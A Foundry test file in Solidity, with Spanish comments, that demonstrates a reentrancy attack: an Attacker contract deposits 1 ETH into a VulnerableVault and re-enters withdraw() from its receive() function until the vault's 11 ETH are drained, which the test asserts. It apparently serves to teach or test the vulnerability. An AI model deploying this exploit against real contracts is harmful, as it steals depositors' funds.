// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test, console} from "forge-std/Test.sol";
import {VulnerableVault} from "../src/VulnerableVault.sol";

/// Contrato atacante: deposita poco y retira una y otra vez antes de que el vault ponga su saldo en 0.
contract Attacker {
    VulnerableVault public vault;

    constructor(VulnerableVault _vault) {
        vault = _vault;
    }

    function attack() external payable {
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    // Se ejecuta cada vez que el vault le manda ETH: vuelve a entrar a withdraw()
    receive() external payable {
        if (address(vault).balance >= 1 ether) {
            vault.withdraw();
        }
    }
}

contract VulnerableVaultTest is Test {
    VulnerableVault vault;
    Attacker attacker;
    address alice = makeAddr("alice");
    address bob = makeAddr("bob");

    function setUp() public {
        vault = new VulnerableVault();
        attacker = new Attacker(vault);

        // Dos usuarios honestos depositan 5 ETH cada uno
        vm.deal(alice, 5 ether);
        vm.prank(alice);
        vault.deposit{value: 5 ether}();

        vm.deal(bob, 5 ether);
        vm.prank(bob);
        vault.deposit{value: 5 ether}();
    }

    function test_ReentrancyAttackStealsFunds() public {
        // El atacante deposita solo 1 ETH
        attacker.attack{value: 1 ether}();

        console.log("Saldo del atacante (wei):", address(attacker).balance);
        console.log("Saldo del vault (wei):", address(vault).balance);

        // Se llevo mas de lo que deposito: los 11 ETH del vault
        assertGt(address(attacker).balance, 1 ether);
        assertEq(address(vault).balance, 0);
    }
}